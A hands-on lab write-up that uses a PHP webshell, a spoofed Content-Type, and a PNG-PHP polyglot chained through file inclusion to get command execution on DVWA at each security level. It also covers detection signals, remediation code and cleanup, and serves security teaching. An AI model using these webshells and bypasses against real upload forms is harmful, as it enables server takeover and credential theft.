# Lab: DVWA File Upload

Turn an "upload your avatar" form into a command shell, then keep the shell working as DVWA's four security levels replace a missing check with a `Content-Type` check, an extension check, and finally a re-encoder.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** File-Handling · **Target:** DVWA v1.10 (`vulnerables/web-dvwa`) · **Difficulty:** Intermediate · **Time:** ~60 min · **OWASP:** A04:2021

> [!info] Provenance — this lab was executed
> Every response body, upload message, uploaded-file listing and log line below was captured on the
> authoring host against `vulnerables/web-dvwa` bound to `127.0.0.1:8081`. The container reports
> `dvwaVersionGet()` as `1.10 *Development*` and runs Apache 2.4.25 (Debian) as `www-data`. Where a
> value is machine-specific — the 32-character stored filename at Impossible, session tokens — your
> instance will differ, and the note says so at the point it matters.

## Objective

Get arbitrary command execution on the web server through a form that only wants a JPEG. You will
finish holding a URL that runs any shell command you put in a query parameter, and you will have
reached it four different ways: by uploading a `.php` file when nothing is checked, by lying in the
`Content-Type` header when only the header is checked, and — when the extension *is* enforced and
the file must genuinely parse as an image — by hiding PHP inside a valid PNG and detonating it
through a second vulnerability. The proof is the string `uid=33(www-data)` returned in an HTTP
response body from a file you put on the server.

## Prerequisites

Knowledge:

- What makes a file "executable" to a web server — see
  [[Static-Files-and-Dynamic-Files-on-the-Server]]. If you think the `.php` extension is a property
  of the file rather than a routing rule in the server configuration, start there.
- The technique background in [[File-Upload-Vulnerabilities]] and [[Upload-Filter-Bypass]].
- Multipart form encoding: what `filename=` and `Content-Type` are inside a part, and who controls
  them (you do — both of them).
- For step 6, the inclusion primitive from [[Lab-DVWA-File-Inclusion]].

Tooling:

- Docker, `curl`, `python3`, and `file` (from `file`/`libmagic`).
- **Not required:** Burp Suite. Every upload here is a multipart POST that `curl -F` builds
  correctly, including the part-level `Content-Type` override that the Medium level turns on. Burp
  Repeater is the professional tool for iterating on this and is documented in [[Burp-Repeater]],
  but it is not installed on the authoring host and nothing in this lab needs it.
- **Not required:** a webshell framework. The payload is one line of PHP, deliberately, so that you
  can read it.

## Environment Setup

Check the port before binding. On the authoring host **port 8080 was already occupied**, so DVWA is
bound to **8081** throughout this folder:

```bash
ss -tlnp | grep -E ':(8080|8081)\b' || echo 'both free'
```

```bash
docker run -d --name dvwa -p 127.0.0.1:8081:80 vulnerables/web-dvwa
```

Wait for MySQL inside the container to come up, then confirm the application answers:

```bash
sleep 12
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8081/
```

```text
302
```

A `302` is correct — an unauthenticated request is redirected to `/login.php`.

Browse to `http://127.0.0.1:8081/setup.php`, click **Create / Reset Database**, log in at
`/login.php` as `admin` / `password`, and set **DVWA Security** on `/security.php`. The same three
steps from the command line, which is how the rest of this lab drives the target:

```bash
mkdir -p /tmp/awast-labs && cd /tmp/awast-labs && rm -f dvwa.jar

# 1. create the database
curl -s -c dvwa.jar http://127.0.0.1:8081/setup.php -o setup.html
T=$(grep -oP "name='user_token' value='\K[0-9a-f]{32}" setup.html)
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "create_db=Create / Reset Database&user_token=$T" http://127.0.0.1:8081/setup.php

# 2. authenticate
LT=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/login.php \
     | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "username=admin&password=password&Login=Login&user_token=$LT" \
  http://127.0.0.1:8081/login.php

# 3. a reusable helper — every level change in this lab calls it
setlevel() {
  ST=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/security.php \
       | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
  curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
    -d "security=$1&seclev_submit=Submit&user_token=$ST" http://127.0.0.1:8081/security.php
  curl -s -b dvwa.jar http://127.0.0.1:8081/security.php \
    | grep -oP 'Security level is currently: <em>\K\w+'
}

setlevel low
```

```text
low
```

The cookie jar now holds the two cookies the rest of the lab needs:

```text
127.0.0.1	FALSE	/	FALSE	0	PHPSESSID	h4rva7q1j18ie37o5ms955i904
127.0.0.1	FALSE	/	FALSE	0	security	low
```

Your `PHPSESSID` will differ. The upload destination is `hackable/uploads/` under the web root, and
it is served by the same Apache instance as the rest of the application — which is the fact the
whole lab rests on.

## Walkthrough

### 1. Read the Low sink

DVWA prints its own source at every level via **View Source**. The Low implementation is four
meaningful lines:

```php
if( isset( $_POST[ 'Upload' ] ) ) {
	// Where are we going to be writing to?
	$target_path  = DVWA_WEB_PAGE_TO_ROOT . "hackable/uploads/";
	$target_path .= basename( $_FILES[ 'uploaded' ][ 'name' ] );

	// Can we move the file to the upload folder?
	if( !move_uploaded_file( $_FILES[ 'uploaded' ][ 'tmp_name' ], $target_path ) ) {
		$html .= '<pre>Your image was not uploaded.</pre>';
	}
	else {
		$html .= "<pre>{$target_path} succesfully uploaded!</pre>";
	}
}

```

Note precisely what is *not* here. There is no check on the extension, no check on the MIME type,
no check on the magic bytes, and no rename. `basename()` strips directory components — so this is
not a path-traversal bug — but the filename it returns is otherwise the attacker's, verbatim,
including its extension. The file lands inside the document root, under a directory Apache is
happy to serve, with a name ending `.php`.

### 2. Upload a webshell

The payload is one line. Keep it readable; you have to be able to explain it in a report.

```bash
cd /tmp/awast-labs
printf '<?php echo "PWNED:"; echo shell_exec($_GET["c"]); ?>\n' > shell.php
```

```http
POST /vulnerabilities/upload/ HTTP/1.1
Host: 127.0.0.1:8081
Cookie: PHPSESSID=<your session>; security=low
Content-Type: multipart/form-data; boundary=----boundary
Content-Length: <length>

------boundary
Content-Disposition: form-data; name="uploaded"; filename="shell.php"
Content-Type: application/octet-stream

<?php echo "PWNED:"; echo shell_exec($_GET["c"]); ?>
------boundary
Content-Disposition: form-data; name="Upload"

Upload
------boundary--
```

The same request through `curl`, which builds the multipart body for you:

```bash
curl -s -b dvwa.jar -F "uploaded=@shell.php" -F "Upload=Upload" \
  http://127.0.0.1:8081/vulnerabilities/upload/ | grep -oE '<pre>.*</pre>'
```

```text
<pre>../../hackable/uploads/shell.php succesfully uploaded!</pre>
```

The application tells you where it put the file. It usually will not in a real target; when it does
not, the standard moves are to guess the conventional upload directory, read it out of the page
source (avatars are frequently rendered with an `<img src=…>` pointing straight at it), or find it
with a content-discovery scan.

### 3. Execute

```http
GET /hackable/uploads/shell.php?c=id;pwd HTTP/1.1
Host: 127.0.0.1:8081
```

```bash
curl -s 'http://127.0.0.1:8081/hackable/uploads/shell.php?c=id;pwd'
```

```text
PWNED:uid=33(www-data) gid=33(www-data) groups=33(www-data)
/var/www/html/hackable/uploads
```

That is remote code execution as `www-data`. Note that no cookie was sent on this request: the
shell is reachable by anyone who knows the URL, which is a material aggravating factor to put in the
report. From here the finding writes itself — read `config/config.inc.php` for the database
credentials, enumerate the container, and see [[Local-File-Inclusion-to-Remote-Code-Execution-Techniques]]
for what a real operator does next.

### 4. Medium — the `Content-Type` check, and why it is not a check

Raise the level and try the identical request:

```bash
setlevel medium
curl -s -b dvwa.jar -F "uploaded=@shell.php" -F "Upload=Upload" \
  http://127.0.0.1:8081/vulnerabilities/upload/ | grep -oE '<pre>.*</pre>'
```

```text
<pre>Your image was not uploaded. We can only accept JPEG or PNG images.</pre>
```

The new code:

```php
	// File information
	$uploaded_name = $_FILES[ 'uploaded' ][ 'name' ];
	$uploaded_type = $_FILES[ 'uploaded' ][ 'type' ];
	$uploaded_size = $_FILES[ 'uploaded' ][ 'size' ];

	// Is it an image?
	if( ( $uploaded_type == "image/jpeg" || $uploaded_type == "image/png" ) &&
		( $uploaded_size < 100000 ) ) {
```

`$_FILES['uploaded']['type']` is **not** derived from the file. PHP copies it out of the
`Content-Type` header of the multipart part, which the client wrote. The server is asking the
attacker what kind of file the attacker sent, and believing the answer. Override the part header —
`curl -F` takes `;type=` for exactly this:

```http
------boundary
Content-Disposition: form-data; name="uploaded"; filename="shell2.php"
Content-Type: image/jpeg

<?php echo "PWNED:"; echo shell_exec($_GET["c"]); ?>
------boundary--
```

```bash
cp shell.php shell2.php
curl -s -b dvwa.jar -F "uploaded=@shell2.php;type=image/jpeg" -F "Upload=Upload" \
  http://127.0.0.1:8081/vulnerabilities/upload/ | grep -oE '<pre>.*</pre>'
curl -s 'http://127.0.0.1:8081/hackable/uploads/shell2.php?c=whoami'
```

```text
<pre>../../hackable/uploads/shell2.php succesfully uploaded!</pre>
PWNED:www-data
```

One header, and the control is gone. The file is still named `.php`, still contains PHP, and still
executes. Generalise the lesson: **any value that arrives in the request is attacker-controlled**,
regardless of how server-ish the variable name looks when it reaches your code.

### 5. High — the extension check and `getimagesize()`

```bash
setlevel high
curl -s -b dvwa.jar -F "uploaded=@shell2.php;type=image/jpeg" -F "Upload=Upload" \
  http://127.0.0.1:8081/vulnerabilities/upload/ | grep -oE '<pre>.*</pre>'
```

```text
<pre>Your image was not uploaded. We can only accept JPEG or PNG images.</pre>
```

High stops trusting the header and looks at the name and the bytes:

```php
	$uploaded_ext  = substr( $uploaded_name, strrpos( $uploaded_name, '.' ) + 1);
	$uploaded_size = $_FILES[ 'uploaded' ][ 'size' ];
	$uploaded_tmp  = $_FILES[ 'uploaded' ][ 'tmp_name' ];

	// Is it an image?
	if( ( strtolower( $uploaded_ext ) == "jpg" || strtolower( $uploaded_ext ) == "jpeg" || strtolower( $uploaded_ext ) == "png" ) &&
		( $uploaded_size < 100000 ) &&
		getimagesize( $uploaded_tmp ) ) {
```

Three conditions, and this time all three are server-side facts. The extension is taken from the
stored name, so it really will be the name on disk. `getimagesize()` parses the file and returns
`false` for anything that is not a recognised image, so a text file with a `.png` name is rejected.

The gap is that **`getimagesize()` validates a prefix, not a whole file.** An image format is a
header followed by data; libgd stops once it has the dimensions and does not care what follows. So
build a file that is a genuine PNG *and* contains PHP:

```bash
python3 - <<'PY'
import base64
# A valid 1x1 PNG, then the payload appended after the image data.
png = base64.b64decode(
    b'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==')
open('payload.png', 'wb').write(
    png + b'\n<?php echo "PWNED:"; echo shell_exec($_GET["c"]); ?>\n')
PY

file payload.png
```

```text
payload.png: PNG image data, 1 x 1, 8-bit/color RGBA, non-interlaced
```

`file` agrees it is a PNG, and so does `getimagesize()`:

```bash
curl -s -b dvwa.jar -F "uploaded=@payload.png;type=image/png" -F "Upload=Upload" \
  http://127.0.0.1:8081/vulnerabilities/upload/ | grep -oE '<pre>.*</pre>'
```

```text
<pre>../../hackable/uploads/payload.png succesfully uploaded!</pre>
```

Accepted at High. But requesting it directly does **not** execute anything — Apache routes by
extension, and `.png` is not mapped to the PHP handler, so the bytes are simply served:

```bash
curl -s 'http://127.0.0.1:8081/hackable/uploads/payload.png?c=id' | tail -c 60 | xxd
```

```text
00000060: 6c6c 5f65 7865 6328 245f 4745 545b 2263  ll_exec($_GET["c
00000070: 225d 293b 203f 3e0a                      "]); ?>.
```

The payload is sitting on the server, intact, inert. This is the state a great many real
assessments stop in, reported as "unrestricted file upload — medium". It is worth more than that,
but only if you can find the second half.

### 6. Chain the upload with an inclusion to execute the image

A file becomes code when *something* interprets it. Apache will not. But DVWA's file-inclusion
endpoint hands whatever path you name to PHP's `include`, and `include` parses its target as PHP
regardless of the file's name or extension — see [[Including-and-Requiring-files]].

The security level is still **High**, where the inclusion filter is a prefix test
(`fnmatch("file*", $file)`). The `file://` stream wrapper begins with the four characters `file`, so
it satisfies the filter and still resolves an absolute path:

```http
GET /vulnerabilities/fi/?page=file%3A%2F%2F%2Fvar%2Fwww%2Fhtml%2Fhackable%2Fuploads%2Fpayload.png&c=id HTTP/1.1
Host: 127.0.0.1:8081
Cookie: PHPSESSID=<your session>; security=high
```

```bash
curl -s -b dvwa.jar --get \
  --data-urlencode 'page=file:///var/www/html/hackable/uploads/payload.png' \
  --data-urlencode 'c=id' \
  'http://127.0.0.1:8081/vulnerabilities/fi/' | grep -aoE 'PWNED:.*'
```

```text
PWNED:uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Execution at the **High** security level, with both of that level's controls intact. Neither
vulnerability alone was rated critical by its own module; together they are remote code execution.
That is the single most important habit this lab teaches — an upload finding's severity is decided
by what else you can reach, so always look for the interpreter before you write the report.

Two other routes to the same place, worth knowing because the inclusion endpoint is often absent:

- **A `.htaccess` upload.** If the upload directory is writable and Apache is configured with
  `AllowOverride` on, uploading a `.htaccess` containing `AddType application/x-httpd-php .png`
  makes Apache itself execute your image. See [[Server-Config-File-Upload]].
- **A parser bug in the image library.** The server does not have to run your file as code for it
  to be dangerous; see [[Image-and-Document-Parser-Attacks]] and, for the archive equivalent,
  [[Archive-Extraction-Attacks]].

### 7. Impossible — what a correct implementation does

```bash
setlevel impossible
UT=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/vulnerabilities/upload/ \
     | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -F "uploaded=@payload.png;type=image/png" -F "Upload=Upload" \
  -F "user_token=$UT" http://127.0.0.1:8081/vulnerabilities/upload/ | grep -oE '<pre>.*</pre>'
```

```text
<pre><a href='../../hackable/uploads/961fd9fc1d433570ed7d99da9a156c8a.png'>961fd9fc1d433570ed7d99da9a156c8a.png</a> succesfully uploaded!</pre>
```

The upload *succeeds* — and is harmless. Inspect what actually landed:

```bash
docker exec dvwa sh -c \
  "grep -c 'php' /var/www/html/hackable/uploads/961fd9fc1d433570ed7d99da9a156c8a.png; \
   ls -l /var/www/html/hackable/uploads/"
```

```text
0
total 20
-rw-r--r-- 1 www-data www-data  90 Aug 20 15:26 961fd9fc1d433570ed7d99da9a156c8a.png
-rw-r--r-- 1 www-data www-data 667 Oct 12  2018 dvwa_email.png
-rw-r--r-- 1 www-data www-data 124 Aug 20 15:25 payload.png
```

The 124-byte file that went in came out as 90 bytes with zero occurrences of the string `php`. The
32-character name is `md5(uniqid() . $uploaded_name)`, so yours will differ. The relevant source:

```php
	$target_file   =  md5( uniqid() . $uploaded_name ) . '.' . $uploaded_ext;
	…
	// Strip any metadata, by re-encoding image (Note, using php-Imagick is recommended over php-GD)
	if( $uploaded_type == 'image/jpeg' ) {
		$img = imagecreatefromjpeg( $uploaded_tmp );
		imagejpeg( $img, $temp_file, 100);
	}
	else {
		$img = imagecreatefrompng( $uploaded_tmp );
		imagepng( $img, $temp_file, 9);
	}
	imagedestroy( $img );
```

This is the correct shape, and it is worth naming each part because these are the controls you will
recommend: the extension is allow-listed against three exact values; the size is capped; the MIME
type *and* `getimagesize()` must agree; the file is **re-encoded** rather than inspected, so only
pixels survive; the stored name is generated server-side so the attacker never chooses an extension
or an overwrite target; and the write is gated by an anti-CSRF token so the upload cannot be
triggered from another origin. Re-encoding is the load-bearing control — every bypass in steps 4
through 6 depended on smuggling non-image bytes through, and re-encoding throws them away by
construction rather than by pattern.

## Expected Result

> [!success] Proof of exploitation
> A request to `http://127.0.0.1:8081/hackable/uploads/shell.php?c=id;pwd` — a file you uploaded
> through the avatar form — returns `PWNED:uid=33(www-data) gid=33(www-data) groups=33(www-data)`
> followed by `/var/www/html/hackable/uploads`. At the **High** level, where that direct route is
> closed, the request
> `GET /vulnerabilities/fi/?page=file:///var/www/html/hackable/uploads/payload.png&c=id` returns the
> same `uid=33(www-data)` line from a file that `file(1)` identifies as `PNG image data, 1 x 1`.

## Detection

What a defender sees, and where. Every line below is from this run's `/var/log/apache2/access.log`
inside the container.

| Source | Signal |
| --- | --- |
| Web server access log — the **upload** | Weak. The upload is a POST, so the filename lives in the request body and never reaches the access log. All a defender sees is `"POST /vulnerabilities/upload/ HTTP/1.1" 200`, which is indistinguishable from a user changing their avatar. Do not build detection here. |
| Web server access log — the **retrieval** | Strong, and this is the one that works: `172.17.0.1 - - [20/Aug/2026:15:25:28 +0000] "GET /hackable/uploads/shell.php?c=id;pwd HTTP/1.1" 200 262 "-" "curl/8.20.0"`. A `.php` request inside an uploads directory is anomalous by definition — that directory should only ever serve images. Alert on the extension, not on the payload. |
| Web server access log — the **chained** case | `"GET /hackable/uploads/payload.png?c=id HTTP/1.1" 200 354` — a query string on a static image is nonsense traffic and a high-quality, low-volume signal. The inclusion request that actually executed it appears separately as a `page=file://…` query on `/vulnerabilities/fi/`. |
| Filesystem monitoring | The strongest control by far. A new file in a web-served directory whose extension is not in the expected set, or whose content contains `<?php` at any offset, is near-zero false positive. `auditd` on the upload directory, or a periodic `grep -rl '<?php' uploads/`, both catch every variant in this lab including the PNG. |
| Process ancestry | `apache2` (or `php-fpm`) spawning `sh`/`id` is the moment the finding becomes an incident. This is the detection that survives all four bypasses, because every one of them ends in the same `shell_exec()`. |
| Response size and content | The successful shell responses were 262 and 163 bytes against a normal page of ~4 KB. An uploads-directory response containing `uid=` is trivially matched at the proxy. |

What a defender would **not** see: the content of the uploaded file, the spoofed `Content-Type`
header, or the appended PHP inside the PNG — none of it is in the access log, and DVWA writes no
application-level audit record of uploads at all. A team relying on the web log alone learns that a
file was uploaded and nothing about what it was.

## Remediation

```php
<?php
// Corrected implementation. Order matters: the cheap rejections come first,
// and the file is never trusted, only rebuilt.

const ALLOWED = ['jpg' => 'image/jpeg', 'jpeg' => 'image/jpeg', 'png' => 'image/png'];
const MAX_BYTES = 2 * 1024 * 1024;

$f = $_FILES['uploaded'] ?? null;
if ($f === null || $f['error'] !== UPLOAD_ERR_OK || $f['size'] > MAX_BYTES) {
    http_response_code(400);
    exit('rejected');
}

// 1. Allow-list the extension by exact match against a fixed map.
$ext = strtolower(pathinfo($f['name'], PATHINFO_EXTENSION));
if (!isset(ALLOWED[$ext])) { http_response_code(400); exit('rejected'); }

// 2. Determine the type from the bytes, server-side. Ignore $f['type'] entirely.
$info = getimagesize($f['tmp_name']);
if ($info === false || $info['mime'] !== ALLOWED[$ext]) {
    http_response_code(400);
    exit('rejected');
}

// 3. Re-encode. Anything that is not pixel data does not survive this step.
$img = ($info['mime'] === 'image/png')
     ? imagecreatefrompng($f['tmp_name'])
     : imagecreatefromjpeg($f['tmp_name']);
if ($img === false) { http_response_code(400); exit('rejected'); }

// 4. Name the file yourself, outside the web root, and record the mapping in the database.
$stored = bin2hex(random_bytes(16)) . '.' . $ext;
$path   = '/var/lib/app/uploads/' . $stored;
($info['mime'] === 'image/png') ? imagepng($img, $path, 9) : imagejpeg($img, $path, 90);
imagedestroy($img);
```

Defence in depth, in priority order:

1. **Store uploads outside the document root** and serve them through a script that sets
   `Content-Type` and `Content-Disposition` from your own database record. A file the web server
   cannot route to can never be executed by it, whatever it contains. This single control defeats
   every bypass in this lab.
2. **Re-encode, do not inspect.** Validation asks "does this look safe?"; re-encoding asks nothing
   and discards everything it does not understand. Prefer a maintained imaging library and keep it
   patched — see [[Image-and-Document-Parser-Attacks]] for why the decoder itself is attack surface.
3. **Generate the stored filename server-side** with `random_bytes()`. This removes extension
   control, overwrite of existing files, traversal, null-byte tricks and shell-metacharacter names
   in one move.
4. **Configure the server to refuse to execute the upload directory** — in Apache
   `php_admin_flag engine off` plus `RemoveHandler`/`RemoveType` in a `<Directory>` block, or in
   nginx simply never routing that location to a FastCGI handler. Set `AllowOverride None` so an
   uploaded `.htaccess` cannot undo it.
5. **Serve uploads from a separate origin** (a distinct hostname or a storage bucket) so a stored
   HTML or SVG file cannot execute script against the application's origin.
6. **Gate the upload with an anti-CSRF token and re-authentication for sensitive uploads.**

The tempting-but-wrong fix is a **deny-list of dangerous extensions**. It will be written as
`.php`, `.php5`, `.phtml` and will miss `.phar`, `.php7`, `.pht`, `.inc`, case variants on
case-insensitive filesystems, trailing dots and spaces, and — as step 6 showed — the case where the
extension was never the deciding factor at all. Allow-list, or better, do not let the attacker
name the file.

## Cleanup

```bash
docker rm -f dvwa
rm -f /tmp/awast-labs/dvwa.jar /tmp/awast-labs/shell.php /tmp/awast-labs/shell2.php \
      /tmp/awast-labs/payload.png /tmp/awast-labs/setup.html
```

You uploaded live webshells into that container. Destroy it rather than reusing it — leaving
`shell.php` in a container you later re-expose is exactly the accident this lab is teaching you to
find. Rebuild from the image and re-run `/setup.php` for the next lab.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `docker: Bind for 127.0.0.1:8080 failed: port is already allocated` | Another service holds 8080 | Bind 8081 as shown; run the `ss -tlnp` check first |
| `curl` returns the login page HTML | Session cookie missing or expired | Re-run the authentication block and reuse `dvwa.jar` |
| `Your image was not uploaded.` at **Low** | The uploads directory is not writable, or the POST is missing the `Upload` field | Confirm `-F "Upload=Upload"` is present; check `docker exec dvwa ls -ld /var/www/html/hackable/uploads` |
| Upload succeeds but the URL 404s | The path in the success message is relative to the module, not to the web root | Request `/hackable/uploads/<name>`, not the literal `../../hackable/uploads/<name>` |
| The shell URL returns the PHP source as text | The file did not land with a `.php` extension, or the directory is not routed to the PHP handler | Re-check the stored filename; at High this is expected — use step 6 |
| Step 6 returns `ERROR: File not found!` | The inclusion filter at High rejected the path | The payload must *start* with the four characters `file` — use the `file://` scheme and an absolute path |
| Step 6 returns the PNG bytes with no `PWNED:` | You requested the file directly instead of through `/vulnerabilities/fi/` | Apache serves `.png`; only `include` executes it |
| Impossible-level upload returns `ERROR: CSRF token is incorrect` | The `user_token` was not read from the upload page itself | Fetch `/vulnerabilities/upload/` and extract the token in the same session immediately before posting |

## References

- [DVWA — digininja/DVWA](https://github.com/digininja/DVWA) — upstream project; the per-level source quoted above is printed by the application's own **View Source** button.
- [PHP Manual — Handling file uploads](https://www.php.net/manual/en/features.file-upload.php) — states that `$_FILES['…']['type']` "is not checked on the PHP side, so don't take its value for granted".
- [PHP Manual — `move_uploaded_file`](https://www.php.net/manual/en/function.move-uploaded-file.php) and [`getimagesize`](https://www.php.net/manual/en/function.getimagesize.php) — the two functions this lab turns on.
- [OWASP Cheat Sheet Series — File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html) — the control list the Remediation section follows.
- [OWASP Web Security Testing Guide — Testing Upload of Malicious Files](https://owasp.org/www-project-web-security-testing-guide/) — the methodology behind steps 2 to 6.
- [CWE-434: Unrestricted Upload of File with Dangerous Type](https://cwe.mitre.org/data/definitions/434.html) — MITRE maps this weakness to OWASP Top Ten 2021 category A04:2021 Insecure Design.
- [Apache HTTP Server — `AllowOverride`](https://httpd.apache.org/docs/2.4/mod/core.html#allowoverride) — the directive that decides whether an uploaded `.htaccess` is honoured.

## Related

- [[File-Upload-Vulnerabilities]] — the technique note this lab puts into practice.
- [[Upload-Filter-Bypass]] — the full catalogue of extension, MIME and content-check bypasses, of which steps 4 and 5 are two.
- [[Server-Config-File-Upload]] — uploading `.htaccess` or `web.config` to make the server itself execute your file.
- [[Polyglot-Files]] — files valid in two formats at once, the general form of the PNG in step 5.
- [[Image-and-Document-Parser-Attacks]] — when the decoder, not the web server, is the vulnerable component.
- [[Archive-Extraction-Attacks]] — the same trust failure applied to zip and tar uploads.
- [[Lab-DVWA-File-Inclusion]] — the second half of the step 6 chain, in full.
- [[Including-and-Requiring-files]] — why `include` executes a `.png`.
- [[Local-File-Inclusion-to-Remote-Code-Execution-Techniques]] — every route from a read or write primitive to execution.
- [[Static-Files-and-Dynamic-Files-on-the-Server]] — the routing rule that decides which uploads are dangerous.
- [[Lab-DVWA-Command-Injection]] — the other DVWA path that ends as `www-data`.
- DVWA-Lab-Setup — build instructions for the target used here.
